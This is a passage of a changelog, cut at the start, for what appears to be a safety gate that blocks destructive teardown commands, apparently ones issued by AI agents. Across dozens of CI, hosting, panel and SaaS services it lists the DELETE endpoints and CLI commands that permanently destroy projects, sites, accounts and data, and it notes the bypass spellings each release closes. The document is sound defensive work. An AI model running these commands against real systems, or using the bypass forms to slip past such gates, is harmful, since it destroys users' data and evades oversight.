/api/v1/workflow-templates/<ns>/<name>, and
/api/v1/cluster-workflow-templates/<name>
on any host (self-hosted, the path segment
is the fingerprint). Named single-run
deletes, suspend/resume, list/get/submit,
and --dry-run forms stay allowed.

- Corpus: 3022/3022 attacks blocked
  (9 new), 0/3204 benign controls
  blocked (9 new).

## 0.21.361 - 2026-12-26

Tekton and Flux kubectl-CR teardown ran
ungated. tkn pipeline delete and tkn task
delete remove the definition estate, so
they now gate, with the persistent
-n/--namespace flag stripped when it rides
before the subcommand. kubectl/oc delete
of a Flux Kustomization (prune
garbage-collects the whole managed
inventory) or HelmRelease (uninstalls the
release) now gates too, closing the bypass
around the gated flux delete CLI forms;
group-qualified kind spellings included.
Run-history deletes (tkn pipelinerun and
taskrun, including --all), source-config
deletes (gitrepository), reads, starts,
and dry runs stay allowed.

- Corpus: 3013/3013 attacks blocked
  (9 new), 0/3195 benign controls
  blocked (9 new).

## 0.21.360 - 2026-12-26

Octopus Deploy project teardown ran
ungated. Project delete is permanent
(vendor warns it cannot be undone), so
octopus project delete and legacy octo
delete-project now gate, as does DELETE
/api/Spaces-<n>/projects/<id> on any host
(the space-id shape is the fingerprint,
self-hosted included). The bare
/api/projects/<id> and
/api/spaces/<space>/projects/<id> forms
are generic REST, so they gate only on
*.octopus.app cloud hosts and stay
allowed on a generic host. Release,
package, and variable deletes, the
reversible octo disable-project, reads,
and deployment creates stay allowed.

- Corpus: 3004/3004 attacks blocked
  (8 new), 0/3186 benign controls
  blocked (10 new).

## 0.21.359 - 2026-12-26

Spinnaker and Argo CD HTTP teardown ran
ungated (argocd app/proj delete CLI was
already gated). Both are self-hosted, so
no host pin exists. spin pipeline delete
(alias del) and Gate DELETE
/pipelines/<app>/<pipeline> delete the
pipeline definition permanently, gated at
the exact terminal path; the one-segment
execution-record delete, reads, and the
trigger POST stay allowed. Argo CD DELETE
/api/v1/applications/<name> cascades to
every managed resource when cascade is
absent or true; the record-only
cascade=false form stays allowed. The
bare applications shape is generic REST,
so the Argo form needs an argo-named host
label or an explicit cascade=true.
Operation terminate, sync, reads, and
project deletes stay allowed.

- Corpus: 2996/2996 attacks blocked
  (9 new), 0/3176 benign controls
  blocked (11 new).

## 0.21.358 - 2026-12-26

Harness and Screwdriver CI teardown ran
ungated. Harness is host-pinned to
app.harness.io, with an optional /gateway
prefix: DELETE /ng/api/organizations/<id>
deletes the organization, DELETE
/ng/api/projects/<id> deletes the project,
and DELETE /pipeline/api/pipelines/<id>
deletes the pipeline. Screwdriver is
self-hosted, so no host pin exists: DELETE
/v4/pipelines/<numeric-id> deletes a
single pipeline permanently, gated
host-agnostically at the exact terminal
path. Scoped connector, environment,
service, secret, trigger, and identity
deletes, Screwdriver secret, cache, and
token deletes, reads, pipeline
execute/start/stop/sync, and the Harness
shapes on a generic host stay allowed.

- Corpus: 2987/2987 attacks blocked
  (8 new), 0/3165 benign controls
  blocked (11 new).

## 0.21.357 - 2026-12-26

Azure DevOps HTTP teardown ran ungated
(az pipelines delete and az repos delete
were already gated). Host-pinned to
dev.azure.com, vsrm.dev.azure.com, and
the legacy <org>.visualstudio.com form.
DELETE /<org>/_apis/projects/<id> queues
whole project deletion, DELETE
/<org>/[<project>/]_apis/git/repositories/
<id> soft-deletes the repo and the
recycleBin form hard-deletes it, DELETE
/<org>/<project>/_apis/build/definitions/
<id> deletes the pipeline and all its
builds, and DELETE release definitions
and release folders delete the release
definition or a folder with all
definitions in it. Team, single
build/release, and work-item deletes,
reads, queue forms, PATCH restore forms,
and the same shapes on a generic host
stay allowed.

- Corpus: 2979/2979 attacks blocked
  (9 new), 0/3154 benign controls
  blocked (10 new).

## 0.21.356 - 2026-12-26

Jenkins HTTP job teardown ran ungated
(jenkins-cli delete-job was already
gated). Jenkins is self-hosted, so no
host pin exists. POST
(/job/<name>)+/doDelete deletes the job
permanently, with nested folders
repeating the segment and an optional
context path before it; the Stapler
doDelete fingerprint gates
host-agnostically. DELETE on the job URL
itself also deletes it (HttpDeletable),
but a bare /job/<name> shape is generic,
so that form gates only on a Jenkins
shaped host (jenkins label or default
8080 port). Scoped build, view, and
computer doDelete, doWipeOutWorkspace,
build triggers, enable/disable, and
reads stay allowed.

- Corpus: 2970/2970 attacks blocked
  (7 new), 0/3144 benign controls
  blocked (10 new).

## 0.21.355 - 2026-12-26

TeamCity and Bamboo CI teardown ran
ungated. Both are self-hosted, so no host
pin exists. TeamCity DELETE
/app/rest/projects/<locator> deletes the
project and DELETE
/app/rest/buildTypes/<locator> deletes the
build configuration, under the optional
httpAuth prefix and optional latest
version segment. Bamboo DELETE
/rest/api/latest/plan/<PROJECT-PLAN>
deletes the plan and DELETE
/rest/api/latest/project/<key> deletes the
project, under the optional bamboo
context path. The /app/rest/ plus
buildTypes and singular plan/project
under latest fingerprints gate
host-agnostically at the exact terminal
path. Scoped parameter, vcs-root,
template, queue, label, and build-history
deletes, disable forms, build triggers,
and reads stay allowed.

- Corpus: 2963/2963 attacks blocked
  (7 new), 0/3134 benign controls
  blocked (10 new).

## 0.21.354 - 2026-12-26

GoCD and Concourse CI teardown ran
ungated. DELETE /go/api/admin/pipelines/
<name> deletes the GoCD pipeline from the
config estate; GoCD is self-hosted, so the
distinctive /go/api/admin/ fingerprint
gates host-agnostically at the exact
terminal path. Concourse teardown is
CLI-only: fly destroy-pipeline (alias dp)
removes the pipeline with all collected
data incl. build history and resource
versions, and fly destroy-team (alias dt)
removes the team with all its pipelines;
-t/--target is now a fly global value flag
so the target form cannot slip past.
Pipeline-group, template, and other scoped
admin deletes, pause, archive, and reads
stay allowed. Buildbot has no documented
builder/project delete endpoint, so no
Buildbot form gates.

- Corpus: 2956/2956 attacks blocked
  (6 new), 0/3124 benign controls
  blocked (8 new).

## 0.21.353 - 2026-12-25

Drone, Woodpecker, and Semaphore CI
teardown ran ungated. DELETE
/api/repos/<owner>/<repo> (Drone) and
DELETE /api/repos/<id> (Woodpecker) only
disable the repo, but the same path with
?remove=true deletes the stored repo
record with its pipelines, secrets,
registries, and crons; both are
self-hosted, so the remove=true marker
gates host-agnostically. Semaphore
project deletion is irreversible and
CLI-only: sem delete project <name>.
Plain disable, scoped secret and cron
deletes, reads, and re-enable stay
allowed.

- Corpus: 2950/2950 attacks blocked
  (4 new), 0/3116 benign controls
  blocked (8 new).

## 0.21.352 - 2026-12-25

Bitrise mobile CI teardown ran ungated.
DELETE /v0.1/apps/<slug> on api.bitrise.io
deletes the app, DELETE
/release-management/v2/apps/v1/<id>
removes it from Release Management with
all releases and artifacts, and the
bitrise api CLI form with a DELETE method
on /apps/<slug> does the same. Scoped
artifact, secret, and cache deletes,
reads, and build triggers stay allowed.
Codemagic has no officially documented
app-delete endpoint, so no Codemagic
form gates.

- Corpus: 2946/2946 attacks blocked
  (4 new), 0/3108 benign controls
  blocked (8 new).

## 0.21.351 - 2026-12-25

AppVeyor CI teardown ran ungated.
DELETE /api/projects/<account>/<slug>
on ci.appveyor.com deletes the whole
CI project. The buildcache subpath
delete is rebuildable cache only, and
scoped build deletes, reads, and build
triggers stay allowed.

- Corpus: 2942/2942 attacks blocked
  (3 new), 0/3100 benign controls
  blocked (6 new).

## 0.21.350 - 2026-12-25

CircleCI and Buildkite CI teardown
ran ungated. DELETE
/api/v2/project/<slug> on
circleci.com deletes the project and
its complete build history (raw or
URL-escaped slug), and DELETE
/api/v2/organization/<id> deletes the
organization. DELETE
/v2/organizations/<org>/pipelines/<slug>
on api.buildkite.com and the GraphQL
pipelineDelete mutation delete the
pipeline. Scoped context, envvar,
checkout-key, member, and trigger
deletes, reads, build triggers, and
pipeline archive stay allowed.

- Corpus: 2939/2939 attacks blocked
  (6 new), 0/3094 benign controls
  blocked (11 new).

## 0.21.349 - 2026-12-25

aaPanel site teardown over HTTP ran
ungated. POST /site?action=DeleteSite
(v2 base /v2/site) on an arbitrary
panel host deletes the website, and
the v1 ftp, database, and path flags
take the associated FTP account,
database, and site files with it.
The checkDeleteSite preview, site
stop, and scoped domain-binding and
database deletes stay allowed.

- Corpus: 2933/2933 attacks blocked
  (4 new), 0/3083 benign controls
  blocked (6 new).

## 0.21.348 - 2026-12-25

Buddy CI/CD project teardown ran
ungated. DELETE
/workspaces/<workspace>/projects/<name>
on api.buddy.works deletes the
project with its pipelines,
environments, and repository.
Scoped pipeline, environment,
domain, and member deletes only
remove one piece, and reads,
pipeline runs, and the same shape
on a generic host stay allowed.

- Corpus: 2929/2929 attacks blocked
  (3 new), 0/3077 benign controls
  blocked (8 new).

## 0.21.347 - 2026-12-25

CyberPanel and OpenPanel panel
teardown ran ungated. cyberpanel
deleteWebsite removes the site
files, child domains, databases,
mailboxes, and DNS zone with no
undo, and deleteUser deletes the
user and users they created.
OpenPanel opencli user-delete
permanently deletes the user and
all associated data (the -y form
skips the prompt), and
domains-delete removes the domain
with its mail, DNS, logs, and DKIM
keys. Scoped forms stay allowed:
suspend and unsuspend disable
without deleting, child-domain,
database, DNS-zone, package, email,
and FTP deletes are scoped, and
opencli admin delete only removes
an admin-panel account.

- Corpus: 2926/2926 attacks blocked
  (7 new), 0/3069 benign controls
  blocked (13 new).

## 0.21.346 - 2026-12-25

Envoyer and DeployHQ deployment
teardown ran ungated. DELETE
/api/projects/<id> on envoyer.io
irreversibly deletes the whole
deployment project, and DELETE
.../environment wipes the stored
environment data and secrets.
DeployHQ dhq projects delete (binary
deployhq) and its raw dhq api DELETE
/projects/<id> escape hatch delete
the project, as does DELETE
/projects/<id> on the per-account
<account>.deployhq.com host. Scoped
server, server-group, hook, and
folder deletes only remove deployment
configuration (the servers and their
files survive), so they stay allowed
with reads, deploy triggers, dhq api
GET forms, and the same shapes on a
generic host.

- Corpus: 2919/2919 attacks blocked
  (6 new), 0/3056 benign controls
  blocked (13 new).

## 0.21.345 - 2026-12-25

DirectAdmin and HestiaCP panel
teardown ran ungated. HestiaCP
v-delete-user deletes the user and
all their resources with no
confirmation prompt, v-delete-domain
removes web, dns, and mail for the
domain, and v-delete-web-domain
removes the domain folder contents,
SSL, and statistics. DirectAdmin
/CMD_API_SELECT_USERS and the page
form /CMD_SELECT_USERS permanently
delete the account on an arbitrary
panel host, but only when delete=yes
is sent, so the gate keys on that
field in the query string or body;
the same endpoint with
suspend=Suspend/Unsuspend only
disables or enables access. Scoped
forms stay allowed: suspend and
unsuspend, single database, mail,
cron, and alias deletes, reads, and
scoped DirectAdmin database deletes.

- Corpus: 2913/2913 attacks blocked
  (8 new), 0/3043 benign controls
  blocked (11 new).

## 0.21.344 - 2026-12-25

cPanel/WHM and Plesk panel teardown
ran ungated. whmapi1 removeacct and
the /scripts/removeacct root form
permanently delete the hosting
account, home files, databases,
mail, cron, and DNS zone included,
and the same delete over HTTP at
/json-api/removeacct on an arbitrary
WHM host now gates host-agnostically.
Plesk bin subscription --remove
deletes the whole subscription with
its sites, files, databases, and
mail; site --remove deletes the
website, and the legacy domain
--remove spelling gates the same
way. Scoped forms stay allowed:
suspend and unsuspend disable access
without deleting data,
--remove-subscription only unbinds
the service plan, site --off
disables, and subdomain removes and
WHM read forms stay allowed.

- Corpus: 2905/2905 attacks blocked
  (9 new), 0/3032 benign controls
  blocked (10 new).

## 0.21.343 - 2026-12-25

Sandstorm and Appliku teardown ran
ungated through their CLIs. sandstorm
uninstall removes the whole
self-hosted server under
/opt/sandstorm, grains and data
included. Appliku apps delete deletes
the app with its databases and volume
files and cannot be undone; the
--confirm name check is one an agent
can fill in, not a control. clusters
delete removes the cluster, and teams
delete schedules the whole team
estate for permanent removal. Scoped
forms stay allowed: sandstorm
stop/start, appliku reads, deploy,
config unset, the deprecated
single-var apps delete-config-var,
and datastore and volume deletes.

- Corpus: 2896/2896 attacks blocked
  (6 new), 0/3022 benign controls
  blocked (10 new).

## 0.21.342 - 2026-12-25

Easypanel, Exoframe, and Elestio
teardown ran ungated through their
CLIs. easypanel (alias ep) projects
destroy permanently deletes the
project with its services, files,
stack, and network; exoframe
remove/rm tears down a whole
deployment; elestio delete-service
deletes the service VM, and projects
or clusters delete takes the whole
estate, backups included. The --yes
and --force flags only skip prompts,
so both spellings gate as
infra_destroy. Scoped forms stay
allowed: easypanel server remove
drops a local profile only, reads,
exoframe deploy and logs, elestio
remove-member, volume detach/delete,
and cicd pipeline-delete.

- Corpus: 2890/2890 attacks blocked
  (8 new), 0/3012 benign controls
  blocked (12 new).

## 0.21.341 - 2026-12-25

CapRover and Portainer self-hosted
teardown ran ungated over HTTP (the
CapRover CLI api form and shaped-host
Portainer stack deletes already gated).
CapRover instances live on arbitrary
hosts, but POST
/api/v2/user/apps/appDefinitions/delete
is distinctive, so it gates
host-agnostically as infra_destroy: it
removes the app irreversibly, volumes
too with the body flag. One-click
repository deletes, reads, and the
deleteImages cleanup path stay allowed.
Portainer DELETE /api/stacks/<id> is
semi-generic, so on an unshaped host it
gates only with the endpointId query
param Portainer requires. Endpoint
deletion only drops the management
connection, workloads keep running, and
stack reads and the same shape without
endpointId stay allowed.

- Corpus: 2882/2882 attacks blocked
  (4 new), 0/3000 benign controls
  blocked (6 new).

## 0.21.340 - 2026-12-25

Dokploy and Coolify self-hosted PaaS
teardown ran ungated over HTTP. Dokploy
instances live on arbitrary hosts, but
its tRPC-style mutation paths are
distinctive, so POST /api/project.remove,
/api/environment.remove,
/api/application.delete,
/api/compose.delete, and the database
.remove forms gate host-agnostically as
infra_destroy. Server removal only drops
management, and stop, deploy, domain,
and read forms stay allowed. Coolify
DELETE shapes under /api/v1 are generic
REST, so applications, services,
databases, and servers gate only on
Coolify Cloud (app.coolify.io), where
they delete with volume and backup
cascade defaults. Nested env and
storage deletes, reads, and the same
shapes on a generic host stay allowed.

- Corpus: 2878/2878 attacks blocked
  (10 new), 0/2994 benign controls
  blocked (10 new).

## 0.21.339 - 2026-12-25

Cleavr and ServerAvatar server-panel
teardown ran ungated. On app.cleavr.io,
DELETE /api/v1/sites/<uuid> deletes the
site (and its database with the body
flag), so it gates as infra_destroy. On
api.serveravatar.com, DELETE
/organizations/<org>/servers/<server>
disconnects the server (it cannot
reconnect without support, and the
deleteFromProvider flag deletes it at
the provider), and the nested
.../applications/<app> form destroys
the application and its files, so both
gate too. Scoped SSL-certificate,
database, and domain deletes, reads, and
the same shapes on a generic host stay
allowed.

- Corpus: 2868/2868 attacks blocked
  (6 new), 0/2984 benign controls
  blocked (8 new).

## 0.21.338 - 2026-12-25

ServerPilot, SpinupWP, and CloudPanel
server-panel teardown ran ungated. On
api.serverpilot.io, DELETE
/v1/sysusers/<id> deletes the system user
with every app and database under it, and
DELETE /v1/apps/<id> deletes the app, so
both gate as infra_destroy; server DELETE
only removes the server from management
and stays allowed. On api.spinupwp.app,
DELETE /v1/sites/<id> and DELETE
/v1/servers/<id> gate, as do the spinupwp
sites:delete and servers:delete CLI
mirrors. CloudPanel has no REST API, so
clpctl site:delete gates with and without
--force. Scoped database, SSL, domain, and
SSH-key deletes, clpctl user:delete and
vhost-template:delete, reads, and the same
shapes on a generic host stay allowed.

- Corpus: 2862/2862 attacks blocked
  (8 new), 0/2976 benign controls
  blocked (10 new).

## 0.21.337 - 2026-12-25

Forge, Ploi, and RunCloud server-panel
teardown ran ungated. On
forge.laravel.com, DELETE
/api/v1/servers/<id> and DELETE
/api/orgs/<org>/servers/<id> delete the
server and everything on it, and the
nested .../sites/<site> forms delete the
site, so all four gate as infra_destroy.
On ploi.io, DELETE /api/servers/<id> and
DELETE /api/servers/<id>/sites/<site> do
the same and gate too. On
manage.runcloud.io, DELETE
/api/v2|v3/servers/<id>/webapps/<id>
deletes the web application with its
files and databases, irreversibly, so it
gates. RunCloud server DELETE only
removes the server from the dashboard by
default, so it stays allowed, as do nested
scoped deletes (ssh keys, domains,
monitors, certificates, database users),
reads, and the same shapes on a generic
host.

- Corpus: 2854/2854 attacks blocked
  (8 new), 0/2966 benign controls
  blocked (9 new).

## 0.21.336 - 2026-12-25

Cloudways and Upsun/Platform.sh REST
teardown ran ungated: DELETE
/api/v1/server/<id> on
api.cloudways.com permanently deletes
the server plus all its applications,
and DELETE /api/v1/app/<id> removes
the application instantly, so both
gate as infra_destroy. On
api.upsun.com and api.platform.sh,
DELETE /organizations/<org> and
DELETE /organizations/<org>/projects/
<project> delete the organization and
the project, the REST mirrors of the
already gated CLI forms, so they gate
too. Scoped credential, CNAME, backup,
domain, and token deletes, environment
deletes (preview precedent), stop and
restart, reads, and the same shapes on
a generic host stay allowed.

- Corpus: 2846/2846 attacks blocked
  (7 new), 0/2957 benign controls
  blocked (8 new).

## 0.21.335 - 2026-12-25

GoDaddy domain cancel and Acquia
organization teardown ran ungated:
DELETE /v1/domains/<domain> on
api.godaddy.com now gates as
infra_destroy; it cancels the
purchased domain irreversibly, like
the already gated Gandi form.
DELETE /api/organizations/<uuid> on
cloud.acquia.com and the acli
api:organizations:delete CLI mirror
delete the organization, so they
gate too. Scoped DNS record,
privacy, member, and admin deletes,
Acquia CD-environment deletes
(CDEs only, preview precedent),
reads, the GoDaddy OTE test host,
and the same shapes on a generic
host stay allowed.

- Corpus: 2839/2839 attacks blocked
  (5 new), 0/2949 benign controls
  blocked (8 new).

## 0.21.334 - 2026-12-25

Pantheon and Pressable managed
hosting teardown ran ungated:
DELETE /v1/sites/<id> on
api.pantheon.io now gates as
infra_destroy; it deletes the site
and all associated memberships.
DELETE /v1/sites/<id>/multidevs/<name>
deletes a whole multidev
environment, and DELETE
/v1/sites/<id> on my.pressable.com
deletes the site (restorable only
as a new site for 14 days), so they
gate too. Scoped domain, backup
schedule, edge-cache, and on-demand
backup deletes, reads, and the same
shapes on a generic host stay
allowed. Flywheel has no documented
public API site delete (dashboard
only), so no gate ships there.

- Corpus: 2834/2834 attacks blocked
  (4 new), 0/2941 benign controls
  blocked (8 new).

## 0.21.333 - 2026-12-25

WP Engine and Kinsta managed
WordPress teardown ran ungated:
DELETE /v1/sites/<id> on
api.wpengineapi.com now gates as
infra_destroy; it deletes the site
and all its installs. DELETE
/v1/installs/<id> permanently deletes
one install with no confirmation
prompt, DELETE /v2/sites/<id> on
api.kinsta.com permanently deletes
the site with all environments,
files, and databases, and DELETE
/v2/sites/environments/<id>
permanently deletes one environment,
so they gate too. Scoped domain and
backup deletes, renames, reads, and
the same shapes on a generic host
stay allowed. SiteGround has no
documented API site delete and
DreamHost websites are read-only in
its v1 API, so no gate ships there.

- Corpus: 2830/2830 attacks blocked
  (4 new), 0/2933 benign controls
  blocked (8 new).

## 0.21.332 - 2026-12-25

Hostinger hosting teardown ran
ungated: on developers.hostinger.com,
DELETE /api/hosting/v1/websites/<domain>
now gates as infra_destroy; it
permanently removes the website with
its files, databases, and
configuration. POST
/api/vps/v1/virtual-machines/<id>/recreate
and its managed-apps twin reinstall
the OS and delete snapshots,
irreversibly losing all VM data, and
DELETE /api/gpu/v1/instances/<id>
destroys the whole GPU instance, so
they gate too. Scoped subdomain,
snapshot, stop, and restart forms,
reads, and the same shapes on a
generic host stay allowed. Bluehost
site deletion is portal only with no
documented API form, so no gate ships
there.

- Corpus: 2826/2826 attacks blocked
  (6 new), 0/2925 benign controls
  blocked (8 new).

## 0.21.331 - 2026-12-25

Fixes the 0.21.330 release, whose
package version string lagged the
project metadata and turned CI red,
and gates two more teardown families
that ran ungated. Gandi: DELETE
/v5/domain/domains/<domain> on
api.gandi.net now gates as
infra_destroy; it deletes the domain
registration. OVHcloud: DELETE
/services/<id> on the OVH API hosts
deletes a service with no
confirmation step, and the POST
terminate, confirm,
skipRetentionPeriod, and product-path
confirmTermination forms delete the
service and its data, so they gate
too. Scoped subpath deletes (Gandi
dnskeys and LiveDNS records, OVH DNS
records), reads, display-name
updates, and the same shapes on a
generic host stay allowed.

- Corpus: 2820/2820 attacks blocked
  (8 new), 0/2917 benign controls
  blocked (8 new).

## 0.21.330 - 2026-12-25

GoDaddy hosting teardown ran
ungated: DELETE
/v1/hosting/apps/<appId> on
api.godaddy.com now gates as
infra_destroy. It permanently
deletes the application (managed
WordPress site or Airo Node.js
app) with its deployments,
imported source, secrets, and
attached domains, with no undo.
Domain detach, DNS record deletes,
renames, reads, and the same shape
on a generic host stay allowed.
IONOS MyWebsite reset is account
dashboard only with no documented
API form, so no gate ships there.

- Corpus: 2812/2812 attacks blocked
  (3 new), 0/2909 benign controls
  blocked (6 new).

## 0.21.329 - 2026-12-25

Duda and Weebly Cloud site
teardown ran ungated: DELETE
/api/sites/multiscreen/<name>,
POST /api/sites/multiscreen/reset,
and DELETE /api/accounts/<name> on
api.duda.co, and DELETE
/user/<user_id>/site/<site_id> on
api.weeblycloud.com now gate as
infra_destroy. Duda site deletion
removes the whole site and cancels
its subscriptions, reset rebuilds
it from scratch or a new template
overwriting pages and store data,
and account deletion permanently
removes a customer account; Weebly
Cloud deletion removes the whole
site. Duda scoped collection, row,
permission-revoke, publish, and
unpublish forms, Weebly scoped page
deletes and publishing, reads, and
the same shapes on a generic host
stay allowed.

- Corpus: 2809/2809 attacks blocked
  (7 new), 0/2903 benign controls
  blocked (11 new).

## 0.21.328 - 2026-12-25

Beehiiv publication and Webflow
site teardown ran ungated: DELETE
/v2/publications/<id> on
api.beehiiv.com and DELETE
/v2/sites/<site_id> on
api.webflow.com now gate as
infra_destroy. Beehiiv deletion
removes the publication with its
subscribers, segments, and metrics,
frees its subdomain, removes custom
domains and its Stripe payout
account, and cancels paid
subscriptions; Webflow deletion
removes the whole site. Beehiiv
scoped post, subscription, segment,
custom-field, and webhook deletes,
the 14-day-delay data-deletion
request, Webflow scoped item
deletes and publishing, reads, and
the same shapes on a generic host
stay allowed.

- Corpus: 2802/2802 attacks blocked
  (6 new), 0/2892 benign controls
  blocked (12 new).

## 0.21.327 - 2026-12-25

Buttondown bulk, Ghost
delete-all-content, and
WordPress.com site teardown ran
ungated: POST /v1/bulk_actions
with type delete_subscribers or
delete_emails and ids ["all"] on
api.buttondown.com, DELETE
/ghost/api/admin/db on any host,
POST /rest/v1.1/sites/<site>/delete
on public-api.wordpress.com, and
POST /api/v1.0/delete-site/<client>/
<site_id> on
atomic-api.wordpress.com now gate
as infra_destroy. Buttondown bulk
delete-all removes every subscriber
or archived email in one request;
Ghost delete-all-content wipes
every post, page, tag, and member
(the path is a Ghost fingerprint,
so self-hosted installs gate too);
WordPress.com deletion permanently
removes the site and its address,
and WP Cloud deletion also removes
files, database, and backups.
Explicit ID lists, single-record
deletes, Kit tag deletes and
unsubscribe, Ghost scoped deletes,
WordPress scoped deletes and
settings updates, reads, and the
same Buttondown and WordPress
shapes on a generic host stay
allowed.

- Corpus: 2796/2796 attacks blocked
  (9 new), 0/2880 benign controls
  blocked (14 new).

## 0.21.326 - 2026-12-25

Typeform form, Calendly
data-compliance, and SurveyMonkey
survey teardown ran ungated:
DELETE /forms/<id> on
api.typeform.com and
api.eu.typeform.com, POST
/data_compliance/deletion/invitees
and /data_compliance/deletion/events
on api.calendly.com, and DELETE
/v3/surveys/<id> on
api.surveymonkey.com now gate as
infra_destroy. Typeform and
SurveyMonkey deletion permanently
removes the form or survey with
all its responses; Calendly
data-compliance deletion submits
irreversible erasure of invitee or
scheduled-event data with no undo
window. Typeform workspace and
named-response deletes, Calendly
deactivation, cancellation, and
webhook deletes, SurveyMonkey
collector and single-response
deletes, Jotform form deletes
(30-day Trash restore), reads, and
the same shapes on a generic host
stay allowed.

- Corpus: 2787/2787 attacks blocked
  (9 new), 0/2866 benign controls
  blocked (15 new).

## 0.21.325 - 2026-12-25

Harvest and Toggl project teardown
ran ungated: DELETE
/v2/projects/<id> on
api.harvestapp.com and DELETE
/api/v9/workspaces/<ws>/projects/<id>
on api.track.toggl.com now gate as
infra_destroy. Harvest deletion
permanently removes the project
with its time, expenses, and linked
retainers; Toggl deletion removes
the workspace project in every
teDeletionMode form. Archiving is
the restorable form in both.
Archive updates, single time-entry
and expense deletes, reads, and the
same path shapes on a generic host
stay allowed.

- Corpus: 2778/2778 attacks blocked
  (6 new), 0/2851 benign controls
  blocked (9 new).

## 0.21.324 - 2026-12-25

Todoist project teardown ran
ungated: DELETE
/rest/v2/projects/<id> and
/api/v1/projects/<id> on
api.todoist.com now gate as
infra_destroy. Both permanently
delete the whole project with
its sections and tasks;
archiving is the restorable form.
Single-task, section, and label
deletes, project archive, reads,
and the same path shapes on a
generic host stay allowed.

- Corpus: 2772/2772 attacks blocked
  (3 new), 0/2842 benign controls
  blocked (7 new).

## 0.21.323 - 2026-12-25

Wrike space and folder teardown
ran ungated: DELETE
/api/v4/spaces/<id> and
/api/v4/folders/<id> on
www.wrike.com now gate as
infra_destroy. Both permanently
delete the whole estate with its
tasks, subfolders, and documents,
irreversibly; the recycle-bin
move is the restorable form.
Single-task deletes, Smartsheet
workspace, folder, and sheet
deletes (contained items
recoverable from Deleted Items
for 30 days), reads, and the same
path shapes on a generic host
stay allowed.

- Corpus: 2769/2769 attacks blocked
  (3 new), 0/2835 benign controls
  blocked (7 new).

## 0.21.322 - 2026-12-25

Trello board teardown ran
ungated: DELETE /1/boards/<id> on
api.trello.com now gates as
infra_destroy. Board deletion is
permanent, with no trash or
soft-delete form, and removes the
board with its lists, cards, and
attachments. Board close and
reopen, card and member deletes,
Basecamp project deletes (trash
only, restorable for weeks),
reads, and the same path shape on
a generic host stay allowed.

- Corpus: 2766/2766 attacks blocked
  (2 new), 0/2828 benign controls
  blocked (7 new).

## 0.21.321 - 2026-12-25

Monday and ClickUp workspace
teardown ran ungated: the
delete_workspace and delete_board
GraphQL mutations on
api.monday.com and DELETE
/api/v2/space/<id> on
api.clickup.com now gate as
infra_destroy. Board deletion is
permanent, and a space delete
cascades its folders, lists, and
tasks. Archive forms, item and
task deletes, narrower ClickUp
folder and list deletes, reads,
and the same shapes on a generic
host stay allowed.

- Corpus: 2764/2764 attacks blocked
  (3 new), 0/2821 benign controls
  blocked (9 new).

## 0.21.320 - 2026-12-25

Linear permanent issue teardown
ran ungated: the GraphQL
issueDelete mutation with
permanentlyDelete: true on
api.linear.app now gates as
infra_destroy, inline or via a
variables entry. It skips the
30-day trash grace period and
removes the issue with its
comments and agent sessions.
Plain issueDelete (trash),
permanentlyDelete: false,
issueArchive, projectDelete,
Asana project and task deletes
(30-day Deleted recovery),
Notion block trash deletes,
reads, and the same mutation
shape on a generic host stay
allowed.

- Corpus: 2761/2761 attacks blocked
  (2 new), 0/2812 benign controls
  blocked (8 new).

## 0.21.319 - 2026-12-25

Gumroad product teardown ran
ungated: DELETE /v2/products/<id>
on api.gumroad.com and the CLI
form gumroad products delete <id>
now gate as infra_destroy. The
delete is permanent with no
undelete form; PUT disable is the
reversible unpublish. Disable and
enable, scoped offer-code deletes,
reads, Lemon Squeezy subscription
cancel deletes, and the same path
shape on a generic host stay
allowed.

- Corpus: 2759/2759 attacks blocked
  (2 new), 0/2804 benign controls
  blocked (7 new).

## 0.21.318 - 2026-12-25

Chargebee billing teardown ran
ungated: POST /api/v2/customers/
<id>/delete and POST
/api/v2/subscriptions/<id>/delete
on a chargebee host now gate as
infra_destroy. The customer form
deletes the customer and every
linked subscription, invoice, and
transaction below it; the
subscription form deletes that
subscription with its invoices and
transactions, both irreversible.
Cancel lifecycle forms,
clear_personal_data compliance
wipes, reads, Paddle archive and
subscription-cancel forms, and the
same shapes on a generic host stay
allowed.

- Corpus: 2757/2757 attacks blocked
  (2 new), 0/2797 benign controls
  blocked (7 new).

## 0.21.317 - 2026-12-25

Square and Shopify bulk commerce
teardown ran ungated: POST
/v2/customers/bulk-delete and POST
/v2/catalog/batch-delete on a
squareup host now gate as
infra_destroy, as does an admin
GraphQL bulkOperationRunMutation
wrapping productDelete on a
myshopify host. The Square forms
permanently delete many customer
profiles across all locations, or up
to 200 catalog objects cascading to
children and variations, in one
call; the Shopify form replays
permanent product deletion over a
staged variables file, wiping the
catalog in one request. Single
product, customer, and
catalog-object deletes, product
archive, bulk query exports, reads,
and the same shapes on a generic
host stay allowed.

- Corpus: 2755/2755 attacks blocked
  (4 new), 0/2790 benign controls
  blocked (8 new).

## 0.21.316 - 2026-12-25

Zendesk bulk teardown ran ungated:
DELETE /api/v2/organizations/
destroy_many on a zendesk host now
gates as infra_destroy, as do DELETE
/api/v2/deleted_tickets/destroy_many
and /api/v2/deleted_tickets/<id>.
The organization form irreversibly
deletes up to 100 organizations in
one call; the deleted-ticket forms
permanently purge soft-deleted
tickets with no recovery. Soft-delete
bulk forms (tickets/destroy_many,
restorable), single organization and
user deletes, reads, and the same
path shapes on a generic host stay
allowed.

- Corpus: 2751/2751 attacks blocked
  (3 new), 0/2782 benign controls
  blocked (7 new).

## 0.21.315 - 2026-12-25

CRM and marketing teardown ran
ungated: DELETE /3.0/lists/<list_id>
on a mailchimp host now gates as
infra_destroy, as do sf org delete
sandbox and its sf env delete
sandbox alias. The Mailchimp form
deletes the whole audience with its
subscriber history, unsubscribes,
complaints, and bounces; the
Salesforce form marks a sandbox
holding copied production data and
config for deletion in the
production org. Member archive
deletes, segment and campaign
deletes, reads, scratch org deletes
(ephemeral by design), single
contact GDPR deletes, and the same
path shape on a generic host stay
allowed.

- Corpus: 2748/2748 attacks blocked
  (3 new), 0/2775 benign controls
  blocked (8 new).

## 0.21.314 - 2026-12-24

Cloudflare account-level teardown
ran ungated in its REST spellings
while the wrangler CLI forms were
gated: DELETE
/client/v4/accounts/<account_id> on
a cloudflare host now gates as
infra_destroy, as do the
account-scoped workers/scripts,
workers/workers, pages/projects,
r2/buckets, storage/kv/namespaces,
d1/database, and queues deletes.
The account delete permanently
removes the account with the zones
and resources under it; the scoped
forms delete the whole app or data
surface (a Pages project with every
deployment, a KV namespace with
every key, a D1 database). Reads,
scoped deletes (one DNS record,
Pages deployment or domain, worker
secret, KV key, R2 object, queue
consumer), cache purges, and the
same path shapes on a generic host
stay allowed.

